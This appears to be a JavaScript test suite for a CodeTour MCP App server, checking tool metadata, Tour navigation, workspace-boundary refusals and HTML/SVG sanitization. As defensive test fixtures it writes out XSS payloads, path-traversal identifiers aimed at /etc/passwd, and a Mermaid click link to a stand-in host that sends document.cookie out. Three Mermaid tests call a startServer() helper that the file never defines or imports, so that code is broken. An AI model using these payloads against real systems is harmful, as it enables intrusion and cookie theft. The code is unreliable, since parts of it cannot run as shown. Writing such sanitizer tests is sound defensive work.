/**
 * Real MCP protocol contract tests of the single CodeTour MCP App.
 * Uses the official MCP v2 Client and Streamable HTTP transport against real
 * Git workspace fixtures. Browser rendering itself is tested with the
 * unmodified upstream ext-apps/basic-host (manual host run, see README).
 *
 * Seams (spec #457 testing decision 1): tool discovery and metadata, resource
 * read, initial selection, navigation on a real two-step Tour, empty Tour,
 * invalid identifiers and out-of-workspace access refused without mutating
 * the selection (ticket #460); sanitized rich HTML and images through the
 * shared ADR 0007 pipeline, hostile-markup filtering, the bundle's CSP with
 * its per-read script nonce, and unavailable-image degradation (ticket #466).
 */
import test from "node:test";
import assert from "node:assert/strict";
import { spawn, execFileSync } from "node:child_process";
import { mkdtempSync, mkdirSync, writeFileSync, rmSync, realpathSync } from "node:fs";
import { createServer } from "node:net";
import os from "node:os";
import path from "node:path";
import { fileURLToPath, pathToFileURL } from "node:url";
import { Client, StreamableHTTPClientTransport } from "@modelcontextprotocol/client";
import { RESOURCE_MIME_TYPE } from "@modelcontextprotocol/ext-apps/server";

const packageDir = path.dirname(fileURLToPath(import.meta.url));
const sleep = ms => new Promise(resolve => setTimeout(resolve, ms));

// A real 1x1 PNG, written into the fixture workspace like a Tour author's image
// (ticket #466).
const TINY_PNG_BASE64 =
  "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mP8/x8AAwMCAO+/lO0AAAAASUVORK5CYII=";

async function unusedPort() {
  const net = createServer();
  await new Promise(resolve => net.listen(0, "127.0.0.1", resolve));
  const port = net.address().port;
  await new Promise(resolve => net.close(resolve));
  return port;
}

async function connectEventually(url, logs) {
  let latest;
  for (let attempt = 0; attempt < 40; attempt++) {
    const client = new Client({ name: "CodeTour MCP smoke", version: "0.1.0" });
    try {
      await client.connect(new StreamableHTTPClientTransport(new URL(url)));
      return client;
    } catch (error) {
      latest = error;
      await client.close().catch(() => {});
      await sleep(100);
    }
  }
  throw new Error("Cannot connect MCP HTTP server: " + String(latest) + "\n" + logs());
}

/** The real two-step Tour fixture the contract navigates (ticket #460). */
const twoStepTour = {
  title: "Protocol fixture",
  steps: [
    { title: "Beginning", description: "First description", file: "src/first.ts", line: 1 },
    { title: "Next", description: "Second description", file: "src/second.ts", line: 2 }
  ]
};

/** The identifier discovery assigns to a Tour file of the fixture workspace. */
function tourId(root, name) {
  return pathToFileURL(path.join(root, ".tours", name)).toString();
}

/**
 * Boots the MCP App server on Streamable HTTP loopback against a real Git
 * workspace fixture holding `tourFiles` (file name → Tour JSON, or null for a
 * workspace without any Tour) plus optional extra `files` (workspace-relative
 * path → string or Buffer, e.g. a Tour author's image), connects the official
 * MCP client and runs `fn({ client, root })`. Server, client and fixture are
 * always cleaned up. One shared seam for every contract test (#460, #466).
 */
async function withMcpAppServer(tourFiles, fn, files = {}) {
  // Canonical spelling: the server resolves the workspace through Git, which
  // returns the real path (macOS /private/... vs the /var/... tmpdir spelling).
  const root = realpathSync(mkdtempSync(path.join(os.tmpdir(), "codetour-mcp-app-")));
  const port = await unusedPort();
  let child;
  let client;
  let stderr = "";
  try {
    execFileSync("git", ["init", "-q", root]);
    if (tourFiles) {
      mkdirSync(path.join(root, ".tours"));
      for (const [name, tour] of Object.entries(tourFiles)) {
        writeFileSync(path.join(root, ".tours", name), JSON.stringify(tour));
      }
    }
    for (const [relative, content] of Object.entries(files)) {
      const target = path.join(root, relative);
      mkdirSync(path.dirname(target), { recursive: true });
      writeFileSync(target, content);
    }
    child = spawn(process.execPath, ["--import", "tsx", "main.ts", "--http"], {
      cwd: packageDir,
      env: { ...process.env, PORT: String(port), CODETOUR_WORKSPACE: root },
      stdio: ["ignore", "ignore", "pipe"]
    });
    child.stderr.setEncoding("utf8");
    child.stderr.on("data", chunk => { stderr += chunk; });
    client = await connectEventually("http://127.0.0.1:" + port + "/mcp", () => stderr);
    await fn({ client, root });
  } finally {
    await client?.close().catch(() => {});
    child?.kill();
    rmSync(root, { force: true, recursive: true });
  }
}

test("official MCP client discovers the app tools and loads the same UI resource", { timeout: 20000 }, async () => {
  await withMcpAppServer({ "sample.tour": twoStepTour }, async ({ client }) => {
    const tools = (await client.listTools()).tools;
    const opening = tools.find(t => t.name === "show_codetour");
    const selection = tools.find(t => t.name === "codetour_step");
    assert.equal(opening?._meta?.ui?.resourceUri, "ui://codetour/reader");
    assert.deepEqual(selection?._meta?.ui?.visibility, ["app"]);

    const resource = await client.readResource({ uri: "ui://codetour/reader" });
    assert.equal(resource.contents[0]?.mimeType, RESOURCE_MIME_TYPE);
    assert.match(resource.contents[0]?.text ?? "", /CodeTour MCP App/);
  });
});

test("show_codetour declares app-only visibility, global and thread Entrypoints and the reader resource (ticket #460)", { timeout: 20000 }, async () => {
  await withMcpAppServer({ "sample.tour": twoStepTour }, async ({ client }) => {
    const tools = (await client.listTools()).tools;
    const opening = tools.find(t => t.name === "show_codetour");
    assert.ok(opening, "show_codetour is discovered");
    // The reader opens on a user action from the Host's own UI — global
    // (app list) and thread (inside a conversation) — never forced by ACP.
    assert.deepEqual(opening._meta?.ui?.entrypoints, [{ type: "global" }, { type: "thread" }]);
    // App-only visibility: the model neither sees nor calls the opening tool.
    assert.deepEqual(opening._meta?.ui?.visibility, ["app"]);
    assert.equal(opening._meta?.ui?.resourceUri, "ui://codetour/reader");
    // A user action opens the view with no arguments.
    assert.deepEqual(opening.inputSchema?.required ?? [], []);

    // The view's own data tool stays app-only and declares no Entrypoint.
    const selection = tools.find(t => t.name === "codetour_step");
    assert.ok(selection, "codetour_step is discovered");
    assert.deepEqual(selection._meta?.ui?.visibility, ["app"]);
    assert.equal(selection._meta?.ui?.resourceUri, "ui://codetour/reader");
    assert.equal(selection._meta?.ui?.entrypoints, undefined);
  });
});

test("the served UI bundle is self-contained: no external origin is loaded (ticket #460)", { timeout: 20000 }, async () => {
  await withMcpAppServer({ "sample.tour": twoStepTour }, async ({ client }) => {
    const resource = await client.readResource({ uri: "ui://codetour/reader" });
    const html = resource.contents[0]?.text ?? "";
    assert.match(html, /CodeTour MCP App/);
    // A user action opens this bundle on local Streamable HTTP with no network
    // dependency: no script, stylesheet, image or frame loads from an external
    // origin. (URL strings inside inlined JavaScript, such as JSON Schema
    // identifiers, are not resource loads and are out of this assertion.)
    const externalLoads = html.match(/(?:src|href)\s*=\s*["'](?:https?:)?\/\/[^"']*["']/gi);
    assert.equal(externalLoads, null, "no external resource loads: " + JSON.stringify(externalLoads));
    assert.equal(/<script[^>]*\ssrc\s*=/i.test(html), false, "no external script tag");
    assert.equal(/<link[^>]*\shref\s*=/i.test(html), false, "no external stylesheet link");
    assert.equal(/<iframe[^>]*\ssrc\s*=/i.test(html), false, "no external frame");
  });
});

test("an empty Tour and a workspace without Tours report explicit empty states (ticket #460)", { timeout: 20000 }, async () => {
  await withMcpAppServer({ "empty.tour": { title: "Empty fixture", steps: [] } }, async ({ client, root }) => {
    // Opening a workspace whose only Tour has no steps is a safe, explicit
    // state — not an error and not a fabricated step.
    const opened = await client.callTool({ name: "show_codetour", arguments: {} });
    assert.notEqual(opened.isError, true);
    const id = opened.structuredContent?.selectedTourId;
    assert.equal(id, tourId(root, "empty.tour"));
    assert.equal(opened.structuredContent?.step, null);
    assert.equal(opened.structuredContent?.message, "This Tour has no steps.");

    // Direct selection of the empty Tour is safe too.
    const selected = await client.callTool({
      name: "codetour_step", arguments: { tourId: id, stepIndex: 0 }
    });
    assert.notEqual(selected.isError, true);
    assert.equal(selected.structuredContent?.selectedTourId, id);
    assert.equal(selected.structuredContent?.step, null);
    assert.equal(selected.structuredContent?.message, "This Tour has no steps.");
  });

  await withMcpAppServer(null, async ({ client }) => {
    // A workspace without any Tour says so explicitly.
    const opened = await client.callTool({ name: "show_codetour", arguments: {} });
    assert.notEqual(opened.isError, true);
    assert.equal(opened.structuredContent?.selectedTourId, null);
    assert.equal(opened.structuredContent?.step, null);
    assert.equal(opened.structuredContent?.message, "No Tours in this workspace.");
    assert.deepEqual(opened.structuredContent?.tours, []);
  });
});

test("selections outside the Tour Workspace are refused without arbitrary access or state change (ticket #460)", { timeout: 20000 }, async () => {
  await withMcpAppServer({ "sample.tour": twoStepTour }, async ({ client, root }) => {
    const first = await client.callTool({ name: "show_codetour", arguments: {} });
    const id = first.structuredContent?.selectedTourId;
    await client.callTool({ name: "codetour_step", arguments: { tourId: id, stepIndex: 1 } });

    // Only Tour identifiers discovered in this workspace are accepted. A real
    // Tour from a different workspace is refused.
    const foreignRoot = realpathSync(mkdtempSync(path.join(os.tmpdir(), "codetour-mcp-app-foreign-")));
    try {
      execFileSync("git", ["init", "-q", foreignRoot]);
      mkdirSync(path.join(foreignRoot, ".tours"));
      writeFileSync(path.join(foreignRoot, ".tours", "foreign.tour"), JSON.stringify({
        title: "Foreign fixture",
        steps: [{ title: "Foreign step", description: "Not in this workspace", file: "src/x.ts", line: 1 }]
      }));
      const foreign = await client.callTool({
        name: "codetour_step", arguments: { tourId: tourId(foreignRoot, "foreign.tour"), stepIndex: 0 }
      });
      assert.equal(foreign.isError, true);
    } finally {
      rmSync(foreignRoot, { force: true, recursive: true });
    }

    // Arbitrary system paths, traversal sequences and non-Tour files — inside
    // or outside the workspace — are not selectors and grant no file access.
    writeFileSync(path.join(root, "notes.md"), "not a Tour");
    const refusedIds = [
      "/etc/passwd",
      "../../etc/passwd",
      "file:///etc/passwd",
      pathToFileURL(path.join(root, "notes.md")).toString(),
      pathToFileURL(root).toString()
    ];
    for (const refusedId of refusedIds) {
      const refused = await client.callTool({
        name: "codetour_step", arguments: { tourId: refusedId, stepIndex: 0 }
      });
      assert.equal(refused.isError, true, "refused identifier: " + refusedId);
    }

    // Invalid step identifiers on a real Tour are refused the same way.
    for (const stepIndex of [123, -1, 1.5]) {
      const refused = await client.callTool({
        name: "codetour_step", arguments: { tourId: id, stepIndex }
      });
      assert.equal(refused.isError, true, "refused step index: " + stepIndex);
    }

    // No refusal mutated the reading selection: reopening still reads the
    // last validly selected step.
    const after = await client.callTool({ name: "show_codetour", arguments: {} });
    assert.notEqual(after.isError, true);
    assert.equal(after.structuredContent?.selectedTourId, id);
    assert.equal(after.structuredContent?.selectedIndex, 1);
    assert.equal(after.structuredContent?.step?.title, "Next");
  });
});

test("official MCP client navigates a real two-step Tour: opening, Next, Previous, direct selection, close and reopen (ticket #460)", { timeout: 20000 }, async () => {
  await withMcpAppServer({ "sample.tour": twoStepTour }, async ({ client, root }) => {
    // Opening on a user action selects the first Tour's first step and carries
    // the data the view renders: title, position N/M and file/line target.
    const first = await client.callTool({ name: "show_codetour", arguments: {} });
    assert.notEqual(first.isError, true);
    const id = first.structuredContent?.selectedTourId;
    assert.equal(id, tourId(root, "sample.tour"));
    assert.equal(first.structuredContent?.selectedIndex, 0);
    assert.equal(first.structuredContent?.step?.title, "Beginning");
    assert.equal(first.structuredContent?.step?.target, "src/first.ts");
    assert.equal(first.structuredContent?.step?.line, 1);
    const listed = first.structuredContent?.tours?.find(tour => tour.id === id);
    assert.equal(listed?.title, "Protocol fixture");
    assert.equal(listed?.steps?.length, 2); // the view renders position "1 / 2"

    // Next: the view's Next button reads the step at selectedIndex + 1.
    const second = await client.callTool({
      name: "codetour_step", arguments: { tourId: id, stepIndex: 1 }
    });
    assert.notEqual(second.isError, true);
    assert.equal(second.structuredContent?.selectedIndex, 1); // position "2 / 2"
    assert.equal(second.structuredContent?.step?.title, "Next");
    assert.equal(second.structuredContent?.step?.target, "src/second.ts");
    assert.equal(second.structuredContent?.step?.line, 2);
    assert.equal(second.structuredContent?.step?.description, "Second description");

    // Previous: the view's Previous button reads the step at selectedIndex - 1.
    const previous = await client.callTool({
      name: "codetour_step", arguments: { tourId: id, stepIndex: 0 }
    });
    assert.notEqual(previous.isError, true);
    assert.equal(previous.structuredContent?.selectedIndex, 0);
    assert.equal(previous.structuredContent?.step?.title, "Beginning");
    assert.equal(previous.structuredContent?.step?.target, "src/first.ts");

    // Direct selection of the second step, then close and reopen the view:
    // the reading selection is restored, not reset to the first step.
    const direct = await client.callTool({
      name: "codetour_step", arguments: { tourId: id, stepIndex: 1 }
    });
    assert.notEqual(direct.isError, true);
    const reopened = await client.callTool({ name: "show_codetour", arguments: {} });
    assert.notEqual(reopened.isError, true);
    assert.equal(reopened.structuredContent?.selectedTourId, id);
    assert.equal(reopened.structuredContent?.selectedIndex, 1);
    assert.equal(reopened.structuredContent?.step?.title, "Next");

    const missing = await client.callTool({
      name: "codetour_step", arguments: { tourId: id, stepIndex: 123 }
    });
    assert.equal(missing.isError, true);

    // A refused step leaves the current selection intact (ticket #459): the
    // next opening still reads the last validly selected step — no reset, no
    // mutation by the failed call.
    const afterMissing = await client.callTool({ name: "show_codetour", arguments: {} });
    assert.notEqual(afterMissing.isError, true);
    assert.equal(afterMissing.structuredContent?.selectedTourId, id);
    assert.equal(afterMissing.structuredContent?.selectedIndex, 1);
    assert.equal(afterMissing.structuredContent?.step?.title, "Next");
  });
});

test("rich Markdown and embedded images reach the reader through the shared ADR 0007 pipeline", { timeout: 20000 }, async () => {
  // Ticket #466, criterion 1: headings, lists, links, code blocks and embedded
  // images on a real Tour, produced by the one shared rendering pipeline —
  // observed at the MCP seam, not through internal structures.
  await withMcpAppServer({ "rich.tour": {
    title: "Rich fixture",
    steps: [
      {
        title: "Rich step",
        description: [
          "# Overview",
          "",
          "First paragraph with [a link](https://example.com/docs).",
          "",
          "- First idea",
          "- Second idea",
          "",
          "```ts",
          "const answer = 42;",
          "```",
          "",
          "![Architecture](images/tiny.png)"
        ].join("\n"),
        file: "src/first.ts",
        line: 1
      },
      { title: "Plain step", description: "Second description", file: "src/second.ts", line: 2 }
    ]
  } }, async ({ client }) => {
    const opened = await client.callTool({ name: "show_codetour", arguments: {} });
    assert.notEqual(opened.isError, true);
    const step = opened.structuredContent?.step;
    assert.equal(step?.title, "Rich step");

    const html = step?.descriptionHtml;
    assert.equal(typeof html, "string", "the reading carries the shared pipeline's sanitized HTML");
    assert.match(html, /<h1>Overview<\/h1>/, "headings render");
    assert.match(html, /<ul>/, "lists render");
    assert.match(html, /<li>First idea<\/li>/);
    assert.match(html, /<a[^>]+href="https:\/\/example\.com\/docs"/, "links render");
    assert.match(html, /<pre><code/, "code blocks render");
    assert.match(html, /const answer = 42;/);
    assert.match(html, /<img[^>]+src="data:image\/png;base64,/, "the embedded image is inlined as a data: URI");
    assert.match(html, /alt="Architecture"/);

    // The prepared Markdown stays available for text-only fallbacks.
    assert.match(step?.description ?? "", /!\[Architecture\]\(data:image\/png;base64,/);
  }, { "images/tiny.png": Buffer.from(TINY_PNG_BASE64, "base64") });
});

test("dangerous markup is filtered and the served bundle loads nothing external", { timeout: 20000 }, async () => {
  // Ticket #466, criterion 2: scripts, attributes and dangerous URIs are
  // filtered by the shared sanitizer, and the bundle's own CSP allows no
  // external loading — observed through the official client, not internals.
  await withMcpAppServer({ "hostile.tour": {
    title: "Hostile fixture",
    steps: [
      {
        title: "Hostile step",
        description: [
          "# Safe heading",
          "",
          "<script>alert(1)</script>",
          "",
          "<img src=\"x\" onerror=\"alert(1)\">",
          "",
          "[Bad link](javascript:alert(1))",
          "",
          "<a href=\"javascript:alert(1)\">Bad raw link</a>",
          "",
          "Surviving text."
        ].join("\n"),
        file: "src/first.ts",
        line: 1
      }
    ]
  } }, async ({ client }) => {
    const opened = await client.callTool({ name: "show_codetour", arguments: {} });
    assert.notEqual(opened.isError, true);
    const html = opened.structuredContent?.step?.descriptionHtml ?? "";
    assert.doesNotMatch(html, /<script|onerror=|href="javascript:/i, "scripts, event handlers and dangerous URI hrefs are filtered");
    assert.match(html, /<h1>Safe heading<\/h1>/, "filtering keeps the readable markup");
    assert.match(html, /Surviving text\./, "filtering keeps the readable text");

    // The served bundle declares a CSP that allows no external origin: the
    // single file inlines its script and styles, and images are data: URIs.
    const resource = await client.readResource({ uri: "ui://codetour/reader" });
    const bundle = resource.contents[0]?.text ?? "";
    const csp = bundle.match(/<meta[^>]+http-equiv="Content-Security-Policy"[^>]+content="([^"]+)"/i)?.[1];
    assert.ok(csp, "the bundle declares a Content-Security-Policy");
    assert.match(csp, /default-src 'none'/, "everything is denied by default");
    assert.match(csp, /img-src data:/, "images load from data: URIs only");
    assert.doesNotMatch(csp, /img-src[^;]*https?:/i, "no external image origin");
    assert.doesNotMatch(bundle, /<script[^>]+src="https?:/i, "no external script");
    assert.doesNotMatch(bundle, /<link[^>]+href="https?:/i, "no external stylesheet");

    // Scripts run under a fresh per-read nonce, never 'unsafe-inline': inline
    // event-handler attributes stay blocked by the CSP itself, so the bundle
    // keeps its script filtering even if the shared sanitizer ever regressed.
    const nonce = csp.match(/script-src 'nonce-([A-Za-z0-9_-]+)'/)?.[1];
    assert.ok(nonce, "script-src requires a nonce");
    assert.doesNotMatch(csp, /script-src[^;]*'unsafe-inline'/, "no unsafe-inline script source");
    assert.ok(
      bundle.includes(`<script type="module" crossorigin nonce="${nonce}">`),
      "the inlined module script carries the same nonce as the policy"
    );
  });
});

test("an existing Mermaid diagram reaches the reader as a sanitized SVG image through the shared pipeline", { timeout: 20000 }, async () => {
  // Ticket #467, criterion 1 (display): a captioned Mermaid fence in a real
  // Tour is drawn by the one shared description renderer (ADR 0045 rasterized
  // mode — the bundle has no Mermaid runtime of its own) and travels through
  // the shared ADR 0007 pipeline. Observed at the MCP seam, not internals.
  const root = mkdtempSync(path.join(os.tmpdir(), "codetour-mcp-app-mermaid-"));
  let child;
  let client;
  try {
    execFileSync("git", ["init", "-q", root]);
    mkdirSync(path.join(root, ".tours"));
    writeFileSync(path.join(root, ".tours", "diagram.tour"), JSON.stringify({
      title: "Diagram fixture",
      steps: [
        {
          title: "Diagram step",
          description: [
            "# Architecture",
            "",
            "Before the diagram.",
            "",
            "**Diagram — Flow**",
            "```mermaid",
            "flowchart TD",
            "  A[Start] --> B[End]",
            "```",
            "",
            "After the diagram."
          ].join("\n"),
          file: "src/first.ts",
          line: 1
        },
        { title: "Plain step", description: "Second description", file: "src/second.ts", line: 2 }
      ]
    }));
    ({ child, client } = await startServer(root));

    const opened = await client.callTool({ name: "show_codetour", arguments: {} });
    assert.notEqual(opened.isError, true);
    const step = opened.structuredContent?.step;
    assert.equal(step?.title, "Diagram step");
    const html = step?.descriptionHtml ?? "";
    const image = html.match(/<img[^>]+src="data:image\/svg\+xml;base64,([A-Za-z0-9+/=]+)"[^>]*>/);
    assert.ok(image, "the Mermaid fence is drawn as an inline sanitized SVG image");
    assert.match(html, /alt="Diagram — Flow"/, "the caption becomes the image alt text");
    assert.match(html, /Before the diagram\./, "the text before the diagram survives");
    assert.match(html, /After the diagram\./, "the text after the diagram survives");

    const svg = Buffer.from(image[1], "base64").toString("utf8");
    assert.match(svg, /<svg/, "the data URI decodes to an SVG document");
    assert.match(svg, /Start/, "the diagram content is actually drawn");
    assert.doesNotMatch(svg, /<script|onload=|javascript:/i, "the drawn SVG is sanitized");

    // The prepared Markdown stays available as the text fallback.
    assert.match(step?.description ?? "", /!\[Diagram — Flow\]\(data:image\/svg\+xml;base64,/);

    // Navigation past the diagram step and back still works.
    const id = opened.structuredContent?.selectedTourId;
    const second = await client.callTool({
      name: "codetour_step", arguments: { tourId: id, stepIndex: 1 }
    });
    assert.notEqual(second.isError, true);
    assert.equal(second.structuredContent?.step?.title, "Plain step");
    const back = await client.callTool({
      name: "codetour_step", arguments: { tourId: id, stepIndex: 0 }
    });
    assert.notEqual(back.isError, true);
    assert.match(back.structuredContent?.step?.descriptionHtml ?? "", /data:image\/svg\+xml;base64,/);
  } finally {
    await client?.close().catch(() => {});
    child?.kill();
    rmSync(root, { force: true, recursive: true });
  }
});

test("the served bundle carries diagram zoom and reset controls under its existing CSP", { timeout: 20000 }, async () => {
  // Ticket #467, criterion 1 (zoom, pan, reset): the single-file bundle
  // exposes per-diagram controls — zoom in, zoom out and reset — as static
  // template markup the view clones around each drawn diagram; pan is a
  // pointer drag on the diagram image itself. Observed on the served
  // resource, not through internals. The controls run inside the same
  // nonce'd module script, so the #466 CSP needs no new origin.
  const root = mkdtempSync(path.join(os.tmpdir(), "codetour-mcp-app-controls-"));
  let child;
  let client;
  try {
    execFileSync("git", ["init", "-q", root]);
    mkdirSync(path.join(root, ".tours"));
    writeFileSync(path.join(root, ".tours", "plain.tour"), JSON.stringify({
      title: "Plain fixture",
      steps: [{ title: "Plain step", description: "Plain description", file: "src/a.ts", line: 1 }]
    }));
    ({ child, client } = await startServer(root));

    const resource = await client.readResource({ uri: "ui://codetour/reader" });
    const bundle = resource.contents[0]?.text ?? "";
    assert.match(bundle, /<template id="diagram-controls">/, "the bundle carries the diagram controls template");
    assert.match(bundle, /data-diagram-action="zoom-in"/, "a zoom-in control exists");
    assert.match(bundle, /data-diagram-action="zoom-out"/, "a zoom-out control exists");
    assert.match(bundle, /data-diagram-action="reset"/, "a reset control exists");

    // The #466 policy is unchanged: no new origin is needed for the controls.
    const csp = bundle.match(/<meta[^>]+http-equiv="Content-Security-Policy"[^>]+content="([^"]+)"/i)?.[1] ?? "";
    assert.match(csp, /default-src 'none'/, "everything is still denied by default");
    assert.match(csp, /img-src data:/, "diagram images still load from data: URIs only");
    assert.doesNotMatch(csp, /img-src[^;]*https?:/i, "no external image origin was added");
    assert.doesNotMatch(csp, /script-src[^;]*'unsafe-inline'/, "scripts still require the per-read nonce");
  } finally {
    await client?.close().catch(() => {});
    child?.kill();
    rmSync(root, { force: true, recursive: true });
  }
});

test("an invalid Mermaid syntax gives a readable diagnostic without blocking the description or navigation", { timeout: 20000 }, async () => {
  // Ticket #467, criterion 2: a captioned fence whose Mermaid source does not
  // parse is replaced by the shared renderer's compact warning, inline in the
  // description — the surrounding text and step navigation stay usable, and
  // no model call is involved (the reading path imports no agent client).
  const root = mkdtempSync(path.join(os.tmpdir(), "codetour-mcp-app-broken-diagram-"));
  let child;
  let client;
  try {
    execFileSync("git", ["init", "-q", root]);
    mkdirSync(path.join(root, ".tours"));
    writeFileSync(path.join(root, ".tours", "broken.tour"), JSON.stringify({
      title: "Broken diagram fixture",
      steps: [
        {
          title: "Broken diagram step",
          description: [
            "# Readable heading",
            "",
            "Text before the broken diagram.",
            "",
            "**Diagram — Broken**",
            "```mermaid",
            "flowchart TD",
            "  A[broken --> B[",
            "```",
            "",
            "Text after the broken diagram."
          ].join("\n"),
          file: "src/first.ts",
          line: 1
        },
        { title: "Plain step", description: "Second description", file: "src/second.ts", line: 2 }
      ]
    }));
    ({ child, client } = await startServer(root));

    const opened = await client.callTool({ name: "show_codetour", arguments: {} });
    assert.notEqual(opened.isError, true, "the invalid diagram does not fail the reading");
    const step = opened.structuredContent?.step;
    assert.equal(step?.title, "Broken diagram step");
    const html = step?.descriptionHtml ?? "";
    assert.match(html, /could not be rendered/, "the shared compact warning is shown inline");
    assert.match(html, /<h1>Readable heading<\/h1>/, "the rest of the description still renders");
    assert.match(html, /Text before the broken diagram\./, "the text before survives");
    assert.match(html, /Text after the broken diagram\./, "the text after survives");
    assert.doesNotMatch(html, /data:image\/svg\+xml;base64,/, "no broken image element is emitted");

    // Navigation on the same reading still works, in both directions.
    const id = opened.structuredContent?.selectedTourId;
    const second = await client.callTool({
      name: "codetour_step", arguments: { tourId: id, stepIndex: 1 }
    });
    assert.notEqual(second.isError, true);
    assert.equal(second.structuredContent?.selectedIndex, 1);
    assert.equal(second.structuredContent?.step?.title, "Plain step");
    const back = await client.callTool({
      name: "codetour_step", arguments: { tourId: id, stepIndex: 0 }
    });
    assert.notEqual(back.isError, true);
    assert.equal(back.structuredContent?.selectedIndex, 0);
    assert.match(back.structuredContent?.step?.descriptionHtml ?? "", /could not be rendered/);
  } finally {
    await client?.close().catch(() => {});
    child?.kill();
    rmSync(root, { force: true, recursive: true });
  }
});

test("a malicious Mermaid diagram is sandboxed: sanitized SVG, no external reference, no model call", { timeout: 20000 }, async () => {
  // Ticket #467, criterion 3: a captioned fence carrying script injection in
  // labels and javascript:/https: click callbacks still renders — and what
  // reaches the reader is the shared renderer's sanitized SVG (mermaid
  // securityLevel "strict" + sanitizeSvg), inside a bundle whose CSP denies
  // every external origin. The reading path exposes only read-only
  // discovery/rendering tools and imports no agent or model client, so no
  // model call is possible in this flow; the test exercises the complete
  // read-and-navigate flow with no agent configured.
  const root = mkdtempSync(path.join(os.tmpdir(), "codetour-mcp-app-evil-diagram-"));
  let child;
  let client;
  try {
    execFileSync("git", ["init", "-q", root]);
    mkdirSync(path.join(root, ".tours"));
    writeFileSync(path.join(root, ".tours", "evil.tour"), JSON.stringify({
      title: "Hostile diagram fixture",
      steps: [
        {
          title: "Hostile diagram step",
          description: [
            "Text before the hostile diagram.",
            "",
            "**Diagram — Attack**",
            "```mermaid",
            "flowchart TD",
            "  A[\"<script>alert(1)</script>\"] --> B[\"<img src=x onerror=alert(1)>\"]",
            "  click A \"javascript:alert(1)\"",
            "  click B \"https://evil.example/exfil?d=document.cookie\"",
            "```",
            "",
            "Text after the hostile diagram."
          ].join("\n"),
          file: "src/first.ts",
          line: 1
        },
        { title: "Plain step", description: "Second description", file: "src/second.ts", line: 2 }
      ]
    }));
    ({ child, client } = await startServer(root));

    const opened = await client.callTool({ name: "show_codetour", arguments: {} });
    assert.notEqual(opened.isError, true, "the hostile diagram does not fail the reading");
    const html = opened.structuredContent?.step?.descriptionHtml ?? "";
    assert.doesNotMatch(html, /<script|onerror=|onclick=|onload=|href="javascript:|href="http/i,
      "no executable markup or external href reaches the description HTML");
    assert.match(html, /Text before the hostile diagram\./, "the text before survives");
    assert.match(html, /Text after the hostile diagram\./, "the text after survives");

    // The diagram still renders: what must be proven is that a REAL render is
    // sanitized, not merely that a rejected fence shows a warning.
    const image = html.match(/<img[^>]+src="data:image\/svg\+xml;base64,([A-Za-z0-9+/=]+)"[^>]*>/);
    assert.ok(image, "the hostile fence still renders as an SVG image");
    const svg = Buffer.from(image[1], "base64").toString("utf8");
    assert.doesNotMatch(svg, /<script|<foreignObject|<iframe|<image|javascript:/i,
      "the drawn SVG carries no script, embedded document, image or javascript: URI");
    assert.doesNotMatch(svg, /\son[a-z]+\s*=/i, "the drawn SVG carries no event-handler attribute");
    assert.doesNotMatch(svg, /(?:xlink:)?href="(?!#)[^"]*"/i,
      "the drawn SVG carries no external href (only fragment references may remain)");
    assert.doesNotMatch(svg, /url\((?!#)[^)]*\)/i,
      "the drawn SVG carries no external CSS url() reference");
    assert.doesNotMatch(svg, /evil\.example|alert\(/, "the attack payload is nowhere in the output");

    // Navigation on the same reading still works, in both directions.
    const id = opened.structuredContent?.selectedTourId;
    const second = await client.callTool({
      name: "codetour_step", arguments: { tourId: id, stepIndex: 1 }
    });
    assert.notEqual(second.isError, true);
    assert.equal(second.structuredContent?.step?.title, "Plain step");
    const back = await client.callTool({
      name: "codetour_step", arguments: { tourId: id, stepIndex: 0 }
    });
    assert.notEqual(back.isError, true);
    assert.equal(back.structuredContent?.selectedIndex, 0);

    // The served bundle still denies every external origin, so even a
    // sanitizer regression could not turn into a network request.
    const resource = await client.readResource({ uri: "ui://codetour/reader" });
    const bundle = resource.contents[0]?.text ?? "";
    const csp = bundle.match(/<meta[^>]+http-equiv="Content-Security-Policy"[^>]+content="([^"]+)"/i)?.[1] ?? "";
    assert.match(csp, /default-src 'none'/);
    assert.match(csp, /img-src data:/);
    assert.doesNotMatch(csp, /img-src[^;]*https?:/i);
    assert.doesNotMatch(bundle, /<script[^>]+src="https?:/i, "no external script");
    assert.doesNotMatch(bundle, /<link[^>]+href="https?:/i, "no external stylesheet");
  } finally {
    await client?.close().catch(() => {});
    child?.kill();
    rmSync(root, { force: true, recursive: true });
  }
});

test("an unavailable image leaves the text and navigation usable without a model call", { timeout: 20000 }, async () => {
  // Ticket #466, criterion 3. The reading path exposes only read-only
  // discovery/rendering tools and imports no agent or model client, so no
  // model call is possible in this flow; the test exercises the complete
  // read-and-navigate flow with no agent configured. Deliberately no
  // images/missing.png in the fixture: the reference is unavailable.
  await withMcpAppServer({ "missing-image.tour": {
    title: "Missing image fixture",
    steps: [
      {
        title: "Step with missing image",
        description: [
          "# Before the image.",
          "",
          "![Ghost](images/missing.png)",
          "",
          "After the image."
        ].join("\n"),
        file: "src/first.ts",
        line: 1
      },
      { title: "Plain step", description: "Second description", file: "src/second.ts", line: 2 }
    ]
  } }, async ({ client }) => {
    const opened = await client.callTool({ name: "show_codetour", arguments: {} });
    assert.notEqual(opened.isError, true);
    const html = opened.structuredContent?.step?.descriptionHtml ?? "";
    assert.match(html, /could not be loaded/, "the shared compact warning replaces the image");
    assert.match(html, /Before the image\./, "the text before the image survives");
    assert.match(html, /After the image\./, "the text after the image survives");
    assert.doesNotMatch(html, /<img/, "no broken image element is emitted");

    // Navigation on the same reading still works, in both directions.
    const id = opened.structuredContent?.selectedTourId;
    const second = await client.callTool({
      name: "codetour_step", arguments: { tourId: id, stepIndex: 1 }
    });
    assert.notEqual(second.isError, true);
    assert.equal(second.structuredContent?.selectedIndex, 1);
    assert.equal(second.structuredContent?.step?.title, "Plain step");
    const back = await client.callTool({
      name: "codetour_step", arguments: { tourId: id, stepIndex: 0 }
    });
    assert.notEqual(back.isError, true);
    assert.equal(back.structuredContent?.selectedIndex, 0);
    assert.match(back.structuredContent?.step?.descriptionHtml ?? "", /could not be loaded/);
  });
});
